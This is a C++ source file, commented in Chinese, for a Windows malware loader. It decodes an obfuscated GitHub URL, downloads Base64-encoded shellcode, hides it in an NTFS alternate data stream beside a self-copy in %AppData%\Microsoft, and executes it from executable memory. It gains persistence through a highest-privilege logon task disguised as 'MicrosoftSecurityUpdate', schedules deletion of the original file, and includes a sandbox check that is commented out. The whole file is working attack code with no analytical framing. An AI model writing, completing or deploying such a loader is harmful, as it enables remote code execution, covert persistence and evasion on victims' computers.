#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <wininet.h>
#include <string>
#include <vector>
#include <iostream>
#include <tlhelp32.h>
#include <shlobj.h>
#include <taskschd.h>
#include <comdef.h>
#include <fstream>
#include <random>
#include <sstream>

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "taskschd.lib")
#pragma comment(lib, "comsuppw.lib")
#pragma comment(linker,"/subsystem:\"Windows\" /entry:\"mainCRTStartup\"")

// Base64加密
std::string Base64Encode(const std::string& input)
{
    // Base64 编码表
    static const std::string base64_chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string ret;
    int i = 0;
    int val = 0;
    int valb = -6;
    for (unsigned char c : input)
    {
        val = (val << 8) + c;
        valb += 8;
        while (valb >= 0)
        {
            ret.push_back(base64_chars[(val >> valb) & 0x3F]);
            valb -= 6;
        }
    }
    // 处理剩余的位数
    if (valb > -6)
    {
        ret.push_back(base64_chars[((val << 8) >> (valb + 8)) & 0x3F]);
    }
    // 添加填充字符 '='
    while (ret.size() % 4 != 0)
    {
        ret.push_back('=');
    }
    return ret;
}

// Base64解码函数，用于解码GitHub上可能经过编码的shellcode
std::vector<BYTE> Base64Decode(const std::string& input)
{
    static const std::string base64_chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

    std::vector<BYTE> output;
    int val = 0, valb = -8;

    for (unsigned char c : input)
    {
        if (isspace(c))
            continue;

        if (c == '=')
            break;

        size_t pos = base64_chars.find(c);
        if (pos == std::string::npos)
            return {}; // 无效字符

        val = (val << 6) + pos;
        valb += 6;

        if (valb >= 0)
        {
            output.push_back((val >> valb) & 0xFF);
            valb -= 8;
        }
    }

    return output;
}

// 从URL下载内容
std::vector<BYTE> DownloadFromURL(const std::string& url)
{
    std::vector<BYTE> result;

    // 初始化WinINet会话
    HINTERNET hSession = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!hSession)
        return result;

    // 打开URL连接
    HINTERNET hConnect = InternetOpenUrlA(hSession, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hConnect)
    {
        InternetCloseHandle(hSession);
        return result;
    }

    // 读取数据
    BYTE buffer[4096];
    DWORD bytesRead;
    while (InternetReadFile(hConnect, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0)
    {
        result.insert(result.end(), buffer, buffer + bytesRead);
    }

    // 清理资源
    InternetCloseHandle(hConnect);
    InternetCloseHandle(hSession);

    return result;
}

// 执行shellcode
bool ExecuteShellcode(const std::vector<BYTE>& shellcode)
{
    if (shellcode.empty())
        return false;

    // 分配可执行内存
    LPVOID mem = VirtualAlloc(NULL, shellcode.size(), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem)
        return false;

    // 复制shellcode到内存
    memcpy(mem, shellcode.data(), shellcode.size());

    // 创建线程执行shellcode
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
    if (!hThread)
    {
        VirtualFree(mem, 0, MEM_RELEASE);
        return false;
    }

    // 等待线程完成
    WaitForSingleObject(hThread, INFINITE);

    // 清理
    CloseHandle(hThread);
    VirtualFree(mem, 0, MEM_RELEASE);

    return true;
}

// 生成随机文件名
std::string GenerateSecureRandomFileName(int len)
{
    const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    std::string result;
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, sizeof(charset) - 2);
    for (int i = 0; i < len; ++i)
        result += charset[dis(gen)];

    return result + ".exe";
}

// 获取 %AppData%\\Microsoft 目录
std::string GetAppDataDirectory()
{
    char appData[MAX_PATH];
    SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appData);
    return std::string(appData) + "\\Microsoft";
}

// 创建计划任务
bool CreateScheduledTaskCOM(const std::wstring& taskName, const std::wstring& exePath)
{
    HRESULT hr = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (FAILED(hr))
        return false;

    ITaskService* pService = NULL;
    hr = CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER, IID_ITaskService, (void**)&pService);
    if (FAILED(hr))
        return false;

    hr = pService->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t());
    if (FAILED(hr))
    {
        pService->Release();
        return false;
    }

    ITaskFolder* pRoot = NULL;
    hr = pService->GetFolder(_bstr_t(L"\\"), &pRoot);
    if (FAILED(hr))
    {
        pService->Release();
        return false;
    }

    pRoot->DeleteTask(_bstr_t(taskName.c_str()), 0);

    ITaskDefinition* pTask = NULL;
    hr = pService->NewTask(0, &pTask);
    if (FAILED(hr))
    {
        pRoot->Release();
        pService->Release();
        return false;
    }

    IRegistrationInfo* pInfo = NULL;
    pTask->get_RegistrationInfo(&pInfo);
    pInfo->put_Author(_bstr_t(L"Microsoft"));
    pInfo->Release();

    IPrincipal* pPrincipal = NULL;
    pTask->get_Principal(&pPrincipal);
    pPrincipal->put_RunLevel(TASK_RUNLEVEL_HIGHEST);
    pPrincipal->Release();

    ITriggerCollection* pTriggers = NULL;
    pTask->get_Triggers(&pTriggers);
    ITrigger* pTrigger = NULL;
    pTriggers->Create(TASK_TRIGGER_LOGON, &pTrigger);
    pTrigger->Release();
    pTriggers->Release();

    IActionCollection* pActions = NULL;
    pTask->get_Actions(&pActions);
    IAction* pAction = NULL;
    pActions->Create(TASK_ACTION_EXEC, &pAction);
    IExecAction* pExec = NULL;
    pAction->QueryInterface(IID_IExecAction, (void**)&pExec);
    pExec->put_Path(_bstr_t(exePath.c_str()));
    pExec->Release();
    pAction->Release();
    pActions->Release();

    IRegisteredTask* pRegTask = NULL;
    hr = pRoot->RegisterTaskDefinition(_bstr_t(taskName.c_str()), pTask,
        TASK_CREATE_OR_UPDATE, _variant_t(), _variant_t(),
        TASK_LOGON_INTERACTIVE_TOKEN, _variant_t(), &pRegTask);

    if (pRegTask)
        pRegTask->Release();

    pTask->Release();
    pRoot->Release();
    pService->Release();
    CoUninitialize();
    return SUCCEEDED(hr);
}

// 从副本加载ADS流执行
bool LoadAndExecuteFromADS(const std::string& exePath)
{
    std::string ads = exePath + ":systemdata";
    std::ifstream file(ads, std::ios::binary);
    if (!file)
        return false;

    std::vector<BYTE> buf((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
    if (!buf.empty())
    {
        if (ExecuteShellcode(buf))
        {
            std::cout << "Shellcode执行成功" << std::endl;
            return true;
        }
        else
        {
            std::cerr << "Shellcode执行失败" << std::endl;
            return false;
        }
    }
    return false;
}

// 沙箱检测
bool IsSandbox()
{
    if (IsDebuggerPresent())
        return true;

    if (GetSystemMetrics(SM_CXSCREEN) < 800 || GetSystemMetrics(SM_CYSCREEN) < 600)
        return true;

    MEMORYSTATUSEX memStatus = { sizeof(memStatus) };
    GlobalMemoryStatusEx(&memStatus);
    if (memStatus.ullTotalPhys < (2ULL << 30))
        return true;

    SYSTEM_INFO sysInfo;
    GetSystemInfo(&sysInfo);
    if (sysInfo.dwNumberOfProcessors < 2)
        return true;

    return false;
}

int main()
{
    //if (IsSandbox())
    //    return 0;

    //Sleep(7000 + rand() % 3000);

    //std::string url = Base64Encode("https://raw.githubusercontent.com/baixiaochun6688/xiaoma/refs/heads/main/base64_output_64.txt");
    // GitHub上存储shellcode的原始文件URL
    // 注意：需要使用raw.githubusercontent.com域名访问原始内容
    std::vector<BYTE> url = Base64Decode("aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL2JhaXhpYW9jaHVuNjY4OC94aWFvbWEvcmVmcy9oZWFkcy9tYWluL2Jhc2U2NF9vdXRwdXRfNjQudHh0");
    if (url.empty())
    {
        std::cerr << "下载地址解析失败" << std::endl;
        return 1;
    }
    std::string githubUrl = std::string(reinterpret_cast<char*>(url.data()), url.size());
    // 从GitHub下载shellcode（假设是Base64编码的）
    std::vector<BYTE> encodedData = DownloadFromURL(githubUrl);
    if (encodedData.empty()) {
        std::cerr << "下载失败" << std::endl;
        return 1;
    }

    // 解码Base64
    std::vector<BYTE> shellcode = Base64Decode(std::string(encodedData.begin(), encodedData.end()));
    if (shellcode.empty()) {
        std::cerr << "解码失败" << std::endl;
        return 1;
    }

    char selfPath[MAX_PATH];
    GetModuleFileNameA(NULL, selfPath, MAX_PATH);

    std::string targetDir = GetAppDataDirectory();
    CreateDirectoryA(targetDir.c_str(), NULL);
    std::string newExe = targetDir + "\\" + GenerateSecureRandomFileName(6);
    std::string adsPath = newExe + ":systemdata";

    if (CopyFileA(selfPath, newExe.c_str(), FALSE))
    {
        std::ofstream adsFile(adsPath, std::ios::binary);
        adsFile.write(reinterpret_cast<char*>(shellcode.data()), shellcode.size());
        adsFile.close();

        CreateScheduledTaskCOM(L"MicrosoftSecurityUpdate", std::wstring(newExe.begin(), newExe.end()));
        MoveFileExA(selfPath, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
        if (!LoadAndExecuteFromADS(newExe))
            return 1;
    }

    return 0;
}
